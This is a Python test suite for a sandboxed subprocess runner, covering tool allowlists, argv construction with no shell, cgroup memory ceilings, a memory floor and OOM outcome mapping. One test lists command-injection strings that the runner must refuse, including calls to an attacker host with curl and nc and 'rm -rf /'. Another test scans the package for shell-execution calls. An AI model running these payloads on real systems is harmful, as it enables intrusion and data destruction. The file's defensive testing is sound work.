"""The subprocess choke point: allowlist, no shell, cgroup ceiling, floor refusal."""

from __future__ import annotations

import pytest

from collectors import memory
from collectors.base import Outcome
from collectors.memory import (
    TIER1_MEMORY_MAX_MB,
    TIER2_MEMORY_MAX_MB,
    TIER3_MEMORY_MAX_MB,
    MemoryFloorRefused,
    ScopeUnsupported,
    ToolRunner,
    UnknownTool,
    build_plain_argv,
    build_scope_argv,
    resolve_executable,
)
from collectors.tests.conftest import FakeSpawn, _Completed, write_meminfo


@pytest.mark.unit
def test_subprocess_argv_is_allowlisted_and_never_shell(host_with_scopes: None) -> None:
    """The named case: argv is a list, the executable is allowlisted, and no shell exists.

    Three independent proofs, because one of them can be fixed by accident and two cannot:
    the builder returns a tuple, the runner hands a *list* to spawn, and the spawn seam in
    this module has no keyword through which a shell could be requested.
    """
    spawn = FakeSpawn([_Completed(0, "ok")])
    runner = ToolRunner(spawn=spawn, meminfo_path="/nonexistent")
    argv = build_scope_argv("render", ["https://example.com/a"], memory_max_mb=TIER2_MEMORY_MAX_MB,
                            exe_path="/usr/local/bin/lp-render")
    assert isinstance(argv, tuple) and all(isinstance(a, str) for a in argv)

    runner.run_tool("render", ["--dump", "dom", "https://example.com/a"], tier=1)
    assert isinstance(spawn.argvs[0], tuple)
    assert spawn.argvs[0][0] == "systemd-run"
    # The separator is located rather than assumed to be third-from-last: build_scope_argv
    # puts its own `--` before the executable, and a fixed tail slice breaks the day a
    # scope property is added — which reads as if the ceiling had moved, not the index.
    sep = spawn.argvs[0].index("--")
    assert spawn.argvs[0][sep + 1] == "/usr/local/bin/lp-render"
    assert spawn.argvs[0][sep + 2:] == ("--dump", "dom", "https://example.com/a")
    assert not any("&" in a or ";" in a for a in spawn.argvs[0][:sep])


@pytest.mark.unit
def test_a_tool_receives_only_the_options_declared_for_it() -> None:
    """TOOL_FLAGS is the executable allowlist seen from the other side.

    Both directions matter: the lane was dead because argv() refused every dash, and a
    blanket acceptance would hand option control to scraped text. So a declared flag
    builds, an undeclared one refuses, and a flag declared for a *different* tool still
    refuses — copying an option between call sites is a wiring bug this catches cheaply.
    """
    built = build_scope_argv("attest", ["--url", "https://example.com"], memory_max_mb=1100,
                             exe_path="/usr/local/bin/burst-attest")
    assert "--url" in built
    for args in (["--no-sandbox"], ["--dump", "dom"]):
        with pytest.raises(memory.validate.UnsafeInput):
            build_scope_argv("attest", args, memory_max_mb=1100,
                             exe_path="/usr/local/bin/burst-attest")
    with pytest.raises(memory.validate.UnsafeInput):
        build_plain_argv("render", ["--org", "abc12345"], exe_path="/usr/local/bin/lp-render")


@pytest.mark.unit
def test_a_name_outside_the_allowlist_raises_rather_than_runs() -> None:
    spawn = FakeSpawn([_Completed(0, "")])
    runner = ToolRunner(spawn=spawn)
    with pytest.raises(UnknownTool):
        runner.run_tool("/bin/sh", ["-c", "id"], tier=0)
    with pytest.raises(UnknownTool):
        runner.run_tool("../evil", [], tier=0)
    assert spawn.argvs == [], "a refused tool must not reach the spawner at all"


@pytest.mark.unit
def test_allowlist_entries_are_basenames_only() -> None:
    for tool_id, exe in memory.TOOL_ALLOWLIST.items():
        assert "/" not in exe and "\\" not in exe, tool_id
        assert exe == exe.strip() and len(exe) <= 32, tool_id


@pytest.mark.unit
def test_resolve_executable_rejects_a_path_traversal_tool_id() -> None:
    with pytest.raises(UnknownTool):
        resolve_executable("nope", which=lambda name, path=None: "/usr/bin/nope")
    # The expectation names the allowlist entry rather than repeating it: this assertion is
    # about resolve_executable prefixing the found path, and a hardcoded basename here goes
    # stale the day a tool is renamed, which reads as a broken resolver rather than a test
    # that was never updated.
    assert (resolve_executable("render", which=lambda name, path=None: f"/usr/bin/{name}")
            == f"/usr/bin/{memory.TOOL_ALLOWLIST['render']}")


@pytest.mark.unit
def test_scope_argv_carries_the_charter_ceiling_and_cpu_quota() -> None:
    argv = build_scope_argv("attest", ["--url", "https://example.com"], memory_max_mb=1100,
                            exe_path="/usr/local/bin/burst-attest")
    text = " ".join(argv)
    assert "--scope" in argv, "a --unit would let the renderer outlive the job"
    assert "-p MemoryMax=1100M" in text
    assert "-p CPUQuota=100%" in text
    assert "-p OOMPolicy=kill" in text
    assert argv.index("--") < argv.index("/usr/local/bin/burst-attest")


@pytest.mark.unit
def test_scope_properties_are_limited_to_the_benign_ones() -> None:
    with pytest.raises(ValueError):
        build_scope_argv("render", [], memory_max_mb=400, property_overrides={"MemoryMax": "99999M"},
                         exe_path="/usr/local/bin/lp-render")
    with pytest.raises(ValueError):
        build_scope_argv("render", [], memory_max_mb=400, property_overrides={"PermsOnly": "yes"},
                         exe_path="/usr/local/bin/lp-render")
    ok = build_scope_argv("render", [], memory_max_mb=400, property_overrides={"TaskMax": "64"},
                          exe_path="/usr/local/bin/lp-render")
    assert "-p TaskMax=64" in " ".join(ok)


@pytest.mark.unit
def test_memory_max_outside_the_sane_range_is_refused() -> None:
    for bad in (0, 8, 64 - 1, 4097, 999999):
        with pytest.raises(Exception):
            build_scope_argv("render", [], memory_max_mb=bad, exe_path="/usr/local/bin/lp-render")


@pytest.mark.unit
def test_a_hostile_scraped_field_cannot_become_an_argument() -> None:
    """The named case: page content is not a command line, whatever the page says."""
    hostile = [
        "--output=/etc/passwd",
        "$(curl attacker.example)",
        "`id`",
        "a;rm -rf /",
        "/tmp/x | nc attacker 4444",
        "x\x00y",
        "line1\nline2",
        "-rf",
    ]
    for value in hostile:
        with pytest.raises(Exception):
            build_scope_argv("handle_sweep", [value], memory_max_mb=400, exe_path="/usr/local/bin/socid")
        with pytest.raises(Exception):
            build_plain_argv("handle_sweep", [value], exe_path="/usr/local/bin/socid")


@pytest.mark.unit
def test_tier2_cannot_be_asked_to_run_unscoped(host_without_scopes: None, tmp_path) -> None:
    """``scoped=False`` is honoured for Tier0 and *ignored* for anything heavier."""
    path = tmp_path / "meminfo"
    write_meminfo(str(path), 4000)
    spawn = FakeSpawn([_Completed(0, "")])
    runner = ToolRunner(spawn=spawn, meminfo_path=str(path))
    with pytest.raises(ScopeUnsupported):
        # No cgroup mechanism here: a scoped tier must refuse rather than run unbounded.
        runner.run_tool("attest", ["--url", "https://example.com"], tier=2, scoped=False)
    assert spawn.argvs == []


@pytest.mark.unit
def test_worker_refuses_tier2_below_the_memory_floor(tmp_path, host_with_scopes: None) -> None:
    """The named case, measured rather than assumed."""
    path = tmp_path / "meminfo"
    path.write_text("MemAvailable:    800000 kB\n", encoding="utf-8")  # 781 MB
    runner = ToolRunner(meminfo_path=str(path), mem_floor_mb=1100, spawn=FakeSpawn([_Completed(0, "")]))
    with pytest.raises(MemoryFloorRefused) as exc:
        runner.assert_tier2_admissible()
    assert exc.value.available_mb == 781 and exc.value.floor_mb == 1100
    assert "800000" not in str(exc.value)          # the raw proc line is not the report
    with pytest.raises(MemoryFloorRefused):
        runner.run_tool("attest", ["--url", "https://example.com"], tier=2)


@pytest.mark.unit
def test_unknown_available_memory_is_refused_not_guessed(tmp_path, host_with_scopes: None) -> None:
    path = tmp_path / "meminfo"
    write_meminfo(str(path), None)  # a meminfo with no MemAvailable line
    runner = ToolRunner(meminfo_path=str(path), spawn=FakeSpawn([_Completed(0, "")]))
    assert runner.available_memory_mb() is None
    with pytest.raises(MemoryFloorRefused):
        runner.assert_tier2_admissible()


@pytest.mark.unit
def test_a_healthy_burst_is_admitted_and_reports_the_measurement(tmp_path, host_with_scopes: None) -> None:
    path = tmp_path / "meminfo"
    write_meminfo(str(path), 2400)
    spawn = FakeSpawn([_Completed(0, "done", "", peak_rss_mb=940)])
    runner = ToolRunner(meminfo_path=str(path), spawn=spawn)
    assert runner.assert_tier2_admissible() == 2400
    run = runner.run_tool("attest", ["--url", "https://example.com"], tier=2)
    assert run.scoped and run.peak_rss_mb == 940
    assert "MemoryMax=1100M" in " ".join(spawn.argvs[0])


@pytest.mark.unit
def test_each_tier_gets_its_own_ceiling(tmp_path, host_with_scopes: None) -> None:
    path = tmp_path / "meminfo"
    write_meminfo(str(path), 2400)
    spawn = FakeSpawn([_Completed(0, ""), _Completed(0, ""), _Completed(0, "")])
    runner = ToolRunner(meminfo_path=str(path), spawn=spawn)
    runner.run_tool("render", ["https://example.com/a"], tier=1)
    runner.run_tool("attest", ["https://example.com/a"], tier=2)
    runner.run_tool("harvest", ["--domain", "example.com"], tier=3)
    ceilings = [" ".join(a) for a in spawn.argvs]
    assert f"MemoryMax={TIER1_MEMORY_MAX_MB}M" in ceilings[0]
    assert f"MemoryMax={TIER2_MEMORY_MAX_MB}M" in ceilings[1]
    assert f"MemoryMax={TIER3_MEMORY_MAX_MB}M" in ceilings[2]


@pytest.mark.unit
def test_cgroup_kill_is_reported_as_a_snipe_not_a_failure(host_with_scopes: None) -> None:
    """host_with_scopes is not decoration here: run_tool resolves the executable before it
    spawns, so on a box without the Tier tools every one of these outcome tests dies in
    FileNotFoundError and proves nothing about the exit code."""
    for code in (137, -9):
        runner = ToolRunner(spawn=FakeSpawn([_Completed(code, "", "")]), meminfo_path="/x")
        run = runner.run_tool("render", ["https://example.com"], tier=1)
        assert run.sniped_oom is True and run.ok is False
        assert runner.outcome_for(run) is Outcome.MEMORY


@pytest.mark.unit
def test_kernel_killed_line_in_stderr_also_counts_as_a_snipe(host_with_scopes: None) -> None:
    runner = ToolRunner(spawn=FakeSpawn([_Completed(1, "", "out of memory: Killed process 4242")]),
                        meminfo_path="/x")
    run = runner.run_tool("render", ["https://example.com"], tier=1)
    assert run.sniped_oom and runner.outcome_for(run) is Outcome.MEMORY


@pytest.mark.unit
def test_our_own_timeout_is_not_reported_as_an_oom(host_with_scopes: None) -> None:
    import subprocess

    def raising_spawn(argv, timeout_s, use_scope):
        raise subprocess.TimeoutExpired(list(argv), timeout_s)

    runner = ToolRunner(spawn=raising_spawn, meminfo_path="/x")
    run = runner.run_tool("render", ["https://example.com"], tier=1)
    assert run.exit_code == 124 and run.sniped_oom is False
    assert runner.outcome_for(run) is Outcome.THROTTLED


@pytest.mark.unit
def test_a_blocked_page_and_a_broken_runtime_map_to_different_outcomes(host_with_scopes: None) -> None:
    runner = ToolRunner(spawn=FakeSpawn([_Completed(22, "", "HTTP/1.1 403")]), meminfo_path="/x")
    assert runner.outcome_for(runner.run_tool("render", ["x"], tier=1)) is Outcome.BLOCKED
    other = ToolRunner(spawn=FakeSpawn([_Completed(1, "", "")]), meminfo_path="/x")
    assert other.outcome_for(other.run_tool("render", ["x"], tier=1)) is Outcome.FAILED


@pytest.mark.unit
def test_cost_record_carries_peak_rss_into_the_job_row(host_with_scopes: None) -> None:
    runner = ToolRunner(spawn=FakeSpawn([_Completed(0, "x" * 40, "", peak_rss_mb=777)]), meminfo_path="/x")
    run = runner.run_tool("render", ["https://example.com"], tier=1)
    cost = run.cost(tool_calls=1)
    assert isinstance(cost, memory.CostRecord) and cost.ram_peak_mb == 777 and cost.bytes_out == 40


@pytest.mark.unit
def test_retained_output_is_capped_so_a_crawl_cannot_eat_the_container(host_with_scopes: None) -> None:
    big = "z" * 100_000
    runner = ToolRunner(spawn=FakeSpawn([_Completed(0, big, "", 0)]), meminfo_path="/x")
    run = runner.run_tool("render", ["https://example.com"], tier=1, max_output_bytes=4096)
    assert len(run.stdout) <= 2048


@pytest.mark.unit
def test_read_mem_available_mb_handles_a_missing_or_malformed_file() -> None:
    assert memory.read_mem_available_mb("/ definitely /not /here") is None
    assert memory.peak_rss_mb_of(999999, proc_root="/nonexistent") is None
    assert memory.oom_killed_events("/nonexistent") is None


@pytest.mark.unit
def test_no_shell_execution_primitive_exists_in_the_package() -> None:
    from collectors.tests.conftest import repo_root

    offenders = []
    for path in list((repo_root() / "collectors").glob("*.py")) + list((repo_root() / "worker").glob("*.py")):
        text = path.read_text(encoding="utf-8")
        for needle in ("shell=True", "os.system(", "os.popen(", "subprocess.getoutput", "bash -c", "/bin/sh -c"):
            if needle in text:
                offenders.append(f"{path.name}:{needle}")
    assert offenders == []
